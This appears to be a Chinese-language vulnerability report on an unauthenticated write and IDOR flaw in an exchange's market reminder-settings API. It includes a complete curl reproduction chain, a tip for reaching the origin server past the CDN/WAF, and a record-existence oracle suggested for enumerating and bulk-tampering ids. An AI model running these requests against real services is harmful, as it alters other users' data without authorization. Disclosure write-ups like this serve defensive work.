# aeget market 事件提醒设置零鉴权写入（unauthorized-write / IDOR）

## 结论

`/futures/fapi/market/v1/public/event/reminder/settings/create` 与 `/update` 完全不需要
Cookie / Authorization / 签名，匿名 POST JSON 即可成功：

- **create**：请求体里的 `userId` 直接决定记录归属，任意 userId 都能建；
- **update**：只按主键 `id` 定位记录后覆盖，不校验 `userId` 与记录的归属关系；
- 因此可以对任意用户写入/篡改提醒配置（业务骚扰、配置污染），
  且对不存在的 id 回 `未找到该记录`，构成**记录存在性 oracle**。

根因是接口挂在 `/v1/public/` 前缀下，只做了"路径公开"而没有做对象级鉴权（无登录态校验 + 无归属校验）。

## 前置条件

1. 能访问目标 market 服务前缀：`https://<HOST>/futures/fapi/market`
2. 无需任何认证、会话、签名
3. 该站点 **TLS1.3 会被重置**，curl 必须 `--tlsv1.2 --tls-max 1.2`；
   直连源站可加 `--resolve HOST:443:<ORIGIN_IP>` 绕开 CDN/WAF

```bash
C="curl -sS -i --tlsv1.2 --tls-max 1.2 --resolve HOST:443:<ORIGIN_IP>"
# 普通可达环境：C="curl -sS -i"
```

## 完整复现链

### 1) 匿名创建（userId 填任意目标用户 id）

```bash
$C -X POST "https://HOST/futures/fapi/market/v1/public/event/reminder/settings/create" \
   -H 'Content-Type: application/json' \
   -d '{"userId":987654322,"tenantId":0,
        "openingReminderEnabled":true,"closingReminderEnabled":true,
        "openingReminderMinutes":15,"closingReminderMinutes":15}'
```

期望：

```
HTTP/1.1 200
{"code":0,"msg":"success","data":null}      # 约 38B
```

### 2) 回读确认真的落库（**定性关键，不能只看 create 返回 success**）

```bash
$C "https://HOST/futures/fapi/market/v1/public/event/reminder/settings/user/987654322"
```

期望：200，`data` 中出现刚提交的 `userId` 与新建的 `id`、`createdTime`，例如：

```json
{"code":0,"data":{"id":999000206,"tenantId":0,"userId":987654322,
  "openingReminderEnabled":true,"closingReminderEnabled":true,
  "openingReminderMinutes":15,"closingReminderMinutes":15,
  "createdTime":"2026-11-03T15:01:36"}}
```

### 3) 按主键无鉴权修改

```bash
$C -X POST "https://HOST/futures/fapi/market/v1/public/event/reminder/settings/update" \
   -H 'Content-Type: application/json' \
   -d '{"id":999000206,"userId":987654322,"tenantId":0,"openingReminderMinutes":45}'
```

期望：`{"code":0,"msg":"success","data":null}`
再走第 2 步回读，`openingReminderMinutes` 应变为 `45`（证明确实写库）。

### 4) 存在性 oracle（必须用不存在的 id，探测即写）

```bash
$C -X POST "https://HOST/futures/fapi/market/v1/public/event/reminder/settings/update" \
   -H 'Content-Type: application/json' \
   -d '{"id":999000999,"userId":987654322,"tenantId":0}'
```

期望：`{"code":-1,"msg":"未找到该记录"}`（约 50B）

判读：

| 响应 | 含义 |
|---|---|
| `code:0, msg:success` | id 存在，且已被本次请求改写 |
| `code:-1, msg:未找到该记录` | id 不存在 |

> 注意：这是一个"写接口当 oracle 用"，任何存在的 id 都会被真实修改。
> 只用不存在的 id 做探测；需要验证写能力时，用自己刚 create 出来的记录 id。

## 失败时的常见原因

1. **连接重置 / 空响应 / 403**：TLS1.3 被重置 → 加 `--tlsv1.2 --tls-max 1.2`；
   若命中 JS 反爬（fl_js_validator 类），会返回 200 但 `text/html` 挑战页
   （几十~几百字节、不含 JSON），这不是漏洞失效。
2. **404**：服务前缀或路径不对。先用 `/v3/api-docs`（springdoc）确认实际网关前缀与路由。
3. **200 但 code≠0**：字段校验失败（缺 `userId`/`tenantId`、类型不符），按响应 msg 补齐。
4. `tenantId` 在业务上是租户隔离键，但本接口不校验，填 0 即可 —— **不要把它当鉴权**。

## 影响与延伸

- 可枚举/覆盖任意用户的提醒设置：对受害者造成提醒骚扰、把用户的行情提醒配置改乱；
- update 的 `code:-1/未找到该记录` 与 `code:0` 可用于**枚举库里存在的 reminder 记录 id**
  （id 疑似自增或大段连续），进而批量篡改；
- 若同一 `/v1/public/` 前缀下还有其它按 userId/id 直改的写接口，属同一类问题，值得整片排查。
